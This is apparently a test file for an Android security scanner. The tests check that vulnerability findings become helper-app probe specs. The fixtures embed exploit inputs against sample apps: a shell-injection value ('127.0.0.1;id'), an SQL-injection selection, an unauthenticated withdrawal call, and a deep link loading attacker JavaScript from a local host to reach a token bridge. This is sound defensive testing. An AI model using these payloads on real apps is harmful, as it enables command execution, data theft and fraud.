import test from "node:test";
import assert from "node:assert/strict";

import { helperSpecFromFinding, helperSpecFromAmStart, needsBenignApk, benignApkSpecs, normalizeHelperSpec } from "../src/dynamic/helper-apk.js";

test("derives a file-read helper for an exported provider openFile finding", () => {
  const finding = {
    id: "HI-01",
    title: "Exported file provider allows arbitrary file reads",
    impact: "A zero-permission app can open content://com.example.app.provider.file/sdcard/Download/test.txt through openFile and read the app's private log directory.",
    evidence: [
      {
        excerpt: "public ParcelFileDescriptor openFile(Uri uri, String mode)",
        claim: "The exported provider implements openFile.",
      },
    ],
    proof_of_concept: {
      title: "Read an arbitrary external-storage file through the exported provider",
      code: "adb shell content read --uri content://com.example.app.provider.file/sdcard/Download/test.txt",
      steps: ["Read the exported provider file with a helper app."],
    },
  };
  const spec = helperSpecFromFinding(finding, { apk: { package: "com.example.app", target_sdk: 34 } });

  assert.ok(spec);
  assert.equal(spec.operation, "open_provider_file");
  assert.equal(spec.mission_id, "HI-01");
  assert.equal(spec.target_package, "com.example.app");
  assert.equal(spec.data, "content://com.example.app.provider.file/sdcard/Download/test.txt");
});


test("invalid deep-link placeholder data is dropped instead of throwing", () => {
  const finding = {
    id: "FN-12",
    title: "Exported deep-link activity SampleAuthActivity accepts external URIs",
    impact: "Another app can launch the exported activity with an external URI.",
    component: {
      kind: "activity",
      name: "com.example.app.SampleAuthActivity",
      action: "android.intent.action.VIEW",
      data: "sample{client-id}://",
    },
    proof_of_concept: {
      type: "adb",
      code: "adb shell am start -n com.example.app/com.example.app.SampleAuthActivity",
      steps: [],
    },
  };
  const spec = helperSpecFromFinding(finding, {
    apk: {
      package: "com.example.app",
      target_sdk: 35,
      components: {
        activities: [{
          name: "com.example.app.SampleAuthActivity",
          exported: true,
          intent_filters: [{
            actions: ["android.intent.action.VIEW"],
            categories: ["android.intent.category.BROWSABLE", "android.intent.category.DEFAULT"],
            data: [{ host: "auth" }, { scheme: "sample{client-id}" }],
            deep_link: false,
          }],
        }],
      },
    },
  });
  assert.ok(spec);
  assert.equal(spec.operation, "start_activity");
  assert.equal(spec.mission_id, "FN-12");
  assert.equal(spec.action, "android.intent.action.VIEW");
  assert.equal(spec.data, "sample{client-id}://auth");
  assert.equal(spec.target_component, "");
  assert.equal(spec.target_package, "com.example.app");
});

test("an update-integrity finding gets a benign and modified APK pair", () => {
  const finding = {
    id: "FN-01",
    title: "OTA update checksum mismatch",
    impact: "The updater installs a downloaded APK without verifying its SHA-256 digest.",
    recommendation: "Verify the digest and signature before installing.",
  };
  assert.equal(needsBenignApk(finding), true);
  const specs = benignApkSpecs(finding, { apk: { package: "com.example.app", target_sdk: 34 }, review_id: "review-1" });
  assert.deepEqual(specs.map((item) => item.role), ["benign", "modified"]);
  assert.match(specs[0].spec.package_name, /^com\.helioscan\.benign\./);
  assert.notEqual(specs[0].spec.package_name, specs[1].spec.package_name);
});

test("a non-update finding does not request a benign APK pair", () => {
  assert.equal(needsBenignApk({ title: "Exported activity accepts external intents", impact: "Any app can launch it." }), false);
});

test("service probe carries the getDeviceKey argument from the PoC", () => {
  const finding = {
    id: "FN-25",
    title: "Exported SampleKeyService lets any app read device key preferences",
    impact: "Any installed app can bind to SampleKeyService and invoke getDeviceKey(\"frontdoor\"), getDeviceKey(\"garage\") or getDeviceKey(\"vault\").",
    evidence: [{ excerpt: "<service android:name=\".SampleKeyService\" android:exported=\"true\" />", claim: "The AIDL service is exported without a permission." }],
    proof_of_concept: {
      type: "manual",
      code: "ISampleKeyService api = ISampleKeyService.Stub.asInterface(binder); api.getDeviceKey(\"vault\");",
      steps: ["Bind to the service and call getDeviceKey(\"vault\")."],
      expected_vulnerable: "getDeviceKey(\"vault\") returns the seeded device key.",
      status: "ready_for_manual_validation",
    },
  };
  const spec = helperSpecFromFinding(finding, {
    apk: {
      package: "com.sample.mobile",
      target_sdk: 34,
      components: { services: [{ name: "com.sample.mobile.SampleKeyService", exported: true }] },
    },
  });
  assert.ok(spec);
  assert.equal(spec.operation, "probe_service");
  assert.equal(spec.target_component, "com.sample.mobile/com.sample.mobile.SampleKeyService");
  assert.equal(spec.extras.probe_key, "vault");
});

test("provider withdrawal manual PoC becomes a helper call_provider call with extras", () => {
  const finding = {
    id: "FN-53",
    title: "Exported LabProvider withdrawal call lacks caller authentication and account ownership checks",
    impact: "Any app can invoke call(\"withdraw\") with an arbitrary accountId and amount.",
    evidence: [{ excerpt: "<provider android:name=\".LabProvider\" android:authorities=\"com.sample.mobile.provider\" android:exported=\"true\" />", claim: "The provider exposing the withdrawal method is exported without permissions." }],
    proof_of_concept: {
      type: "manual",
      code: "Bundle extras = new Bundle();\nextras.putLong(\"accountId\", 1L);\nextras.putInt(\"amount\", 1);\nBundle result = getContentResolver().call(Uri.parse(\"content://com.sample.mobile.provider\"), \"withdraw\", null, extras);",
      status: "ready_for_manual_validation",
      expected_vulnerable: "The call succeeds and returns ok=true, owner=alice.",
    },
  };
  const spec = helperSpecFromFinding(finding, {
    apk: {
      package: "com.sample.mobile",
      target_sdk: 34,
      components: { providers: [{ name: "com.sample.mobile.LabProvider", exported: true, authorities: ["com.sample.mobile.provider"] }] },
    },
  });
  assert.ok(spec);
  assert.equal(spec.operation, "call_provider");
  assert.equal(spec.source, undefined);
  assert.equal(spec.action, "withdraw");
  assert.equal(spec.data, "content://com.sample.mobile.provider");
  assert.equal(spec.extras.accountId, 1);
  assert.equal(spec.extras.amount, 1);
});


test("hosted deep-link am start becomes a helper activity probe with the attacker URL", () => {
  const finding = {
    id: "FN-01",
    title: "Exported deep link loads attacker-controlled URLs into a WebView with a token bridge",
    impact: "Any app can launch DeepLinkActivity with sample://open?url=... and load attacker JavaScript.",
    proof_of_concept: {
      type: "adb",
      code: "adb shell am start -a android.intent.action.VIEW -n com.sample.mobile/.DeepLinkActivity -d 'sample://open?url=http://10.0.2.2:8080/attacker-page/token/config'",
      steps: [],
    },
  };
  const spec = helperSpecFromAmStart(finding, {
    apk: {
      package: "com.sample.mobile",
      target_sdk: 34,
      components: {
        activities: [{
          name: "com.sample.mobile.DeepLinkActivity",
          exported: true,
          intent_filters: [{
            actions: ["android.intent.action.VIEW"],
            categories: ["android.intent.category.DEFAULT", "android.intent.category.BROWSABLE"],
            data: [{ scheme: "sample", host: "open" }],
          }],
        }],
      },
    },
  });
  assert.ok(spec);
  assert.equal(spec.operation, "start_activity");
  assert.equal(spec.action, "android.intent.action.VIEW");
  assert.equal(spec.data, "sample://open?url=http://10.0.2.2:8080/attacker-page/token/config");
  assert.equal(spec.target_component, "");
  assert.equal(spec.mission_id, "FN-01");
});

test("an unhosted attacker-page placeholder is not sent to a helper probe", () => {
  const finding = {
    id: "FN-01",
    title: "Exported deep link loads attacker-controlled URLs into a WebView with a token bridge",
    impact: "Any app can launch DeepLinkActivity with sample://open?url=...",
    proof_of_concept: {
      type: "adb",
      code: "adb shell am start -a android.intent.action.VIEW -n com.sample.mobile/.DeepLinkActivity -d 'sample://open?url=<ATTACKER_PAGE_URL>'",
      steps: [],
    },
  };
  assert.equal(helperSpecFromAmStart(finding, {
    apk: {
      package: "com.sample.mobile",
      target_sdk: 34,
      components: { activities: [{ name: "com.sample.mobile.DeepLinkActivity", exported: true }] },
    },
  }), null);
});

test("UI text entry and tap steps become helper extras and observe_tap", () => {
  const context = {
    apk: {
      package: "com.sample.mobile",
      target_sdk: 34,
      components: {
        activities: [{ name: "com.sample.mobile.DiagnosticsActivity", exported: true, intent_filters: [] }],
      },
    },
  };
  const fromSteps = helperSpecFromAmStart({
    id: "FN-02",
    title: "OS command executed with user-controlled input",
    impact: "The app runs a shell command built from input text.",
    proof_of_concept: {
      type: "adb",
      code: "adb shell am start -n com.sample.mobile/.DiagnosticsActivity",
      steps: ["Launch DiagnosticsActivity.", "Enter 127.0.0.1;id in the host field.", "Tap Run test and observe the output contains the uid line from id."],
    },
  }, context);
  assert.ok(fromSteps);
  assert.equal(fromSteps.target_component, "com.sample.mobile/com.sample.mobile.DiagnosticsActivity");
  assert.equal(fromSteps.extras.host, "127.0.0.1;id");
  assert.equal(fromSteps.observe_tap, true);

  const fromCommand = helperSpecFromAmStart({
    id: "FN-20",
    title: "Shell command is built with string concatenation",
    impact: "Any installed app can launch DiagnosticsActivity with a host extra containing shell metacharacters.",
    proof_of_concept: {
      type: "adb",
      code: "adb shell am start -n com.sample.mobile/.DiagnosticsActivity --es host '127.0.0.1;id'",
      steps: ["Tap the Run test button."],
    },
  }, context);
  assert.ok(fromCommand);
  assert.equal(fromCommand.extras.host, "127.0.0.1;id");
  assert.equal(fromCommand.observe_tap, true);
});

test("provider query command carries the SQL-injection selection into helper extras", () => {
  const finding = {
    id: "FN-19",
    title: "Exported LabProvider concatenates caller-controlled selection into raw SQL",
    impact: "Any app can query content://com.sample.mobile.provider/accounts with a crafted selection.",
    evidence: [{ excerpt: "<provider android:name=\".LabProvider\" android:authorities=\"com.sample.mobile.provider\" android:exported=\"true\" />", claim: "The provider is exported." }],
    proof_of_concept: {
      type: "adb",
      code: "adb shell content query --uri content://com.sample.mobile.provider/accounts --where \"\\'OR\\'1=\\'1\"",
      request: {
        commands: [{
          argv: ["shell", "content", "query", "--uri", "content://com.sample.mobile.provider/accounts", "--where", "\\'OR\\'1=\\'1"],
        }],
      },
      steps: [],
    },
  };
  const spec = helperSpecFromFinding(finding, {
    apk: {
      package: "com.sample.mobile",
      target_sdk: 34,
      components: { providers: [{ name: "com.sample.mobile.LabProvider", exported: true, authorities: ["com.sample.mobile.provider"] }] },
    },
  });
  assert.ok(spec);
  assert.equal(spec.operation, "query_provider");
  assert.equal(spec.data, "content://com.sample.mobile.provider/accounts");
  assert.equal(spec.extras.selection, "' OR 1=1 --");
});


test("normalizes a multi-step helper mission under one package", () => {
  const spec = normalizeHelperSpec({
    package_name: "com.helioscan.probe.pmission",
    label: "Mission helper",
    operation: "mission",
    mission_id: "AP-H01",
    target_package: "com.sample.mobile",
    steps: [
      {
        operation: "query_provider",
        target_package: "com.sample.mobile",
        target_component: "com.sample.mobile/com.sample.mobile.LabProvider",
        data: "content://com.sample.mobile.provider/accounts",
        extras: { selection: "' OR 1=1 --" },
      },
      {
        operation: "call_provider",
        target_package: "com.sample.mobile",
        target_component: "com.sample.mobile/com.sample.mobile.LabProvider",
        action: "withdraw",
        data: "content://com.sample.mobile.provider",
        extras: { accountId: "{{step1.values.accountId}}", amount: 1 },
      },
    ],
  });
  assert.equal(spec.operation, "mission");
  assert.equal(spec.target_package, "com.sample.mobile");
  assert.equal(spec.steps.length, 2);
  assert.equal(spec.steps[0].operation, "query_provider");
  assert.equal(spec.steps[1].operation, "call_provider");
  assert.equal(spec.steps[1].extras.accountId, "{{step1.values.accountId}}");
});

test("rejects an empty or nested mission spec", () => {
  assert.throws(() => normalizeHelperSpec({
    package_name: "com.helioscan.probe.pempty",
    operation: "mission",
  }), /at least one step/i);
  assert.throws(() => normalizeHelperSpec({
    package_name: "com.helioscan.probe.pnested",
    operation: "mission",
    steps: [{ operation: "mission", target_package: "com.sample.mobile" }],
  }), /unsupported helper mission step/i);
});

test("explicit component service probe carries multiple derived getDeviceKey suffixes", () => {
  const finding = {
    id: "FN-26",
    title: "Exported service SampleKeyService is bindable by other apps",
    impact: "The exported service exposes getDeviceKey().",
    component: { kind: "service", name: "com.sample.mobile.SampleKeyService" },
    evidence: [{ excerpt: 'getString("device_key_frontdoor") getString("device_key_garage") getString("device_key_vault")', claim: "prefs" }],
    proof_of_concept: { type: "adb", code: "adb shell am startservice -n com.sample.mobile/.SampleKeyService", steps: [] },
  };
  const spec = helperSpecFromFinding(finding, {
    apk: {
      package: "com.sample.mobile",
      target_sdk: 34,
      components: { services: [{ name: "com.sample.mobile.SampleKeyService", exported: true }] },
    },
  });
  assert.ok(spec);
  assert.equal(spec.operation, "probe_service");
  assert.equal(spec.extras.probe_key, "frontdoor");
  const keys = JSON.parse(spec.extras.probe_keys);
  assert.ok(keys.includes("frontdoor"));
  assert.ok(keys.includes("garage"));
  assert.ok(keys.includes("vault"));
});


test("synthetic generic verification PoCs never become helper probes", () => {
  const context = {
    apk: {
      package: "cn.example.app",
      target_sdk: 34,
      components: { activities: [{ name: "cn.example.app.ui.SplashActivity", exported: true }] },
    },
  };
  const finding = {
    id: "FN-20",
    title: "Heavy Tracker Footprint",
    impact: "Includes multiple analytics SDKs.",
    proof_of_concept: {
      type: "manual",
      synthetic: true,
      title: "Validate: Heavy Tracker Footprint",
      code: "adb shell am start -n cn.example.app/cn.example.app.ui.SplashActivity",
      notes: ["Generated deterministically from static evidence; no runner execution is offered."],
    },
  };
  assert.equal(helperSpecFromFinding(finding, context), null);
  assert.equal(helperSpecFromAmStart(finding, context), null);
});
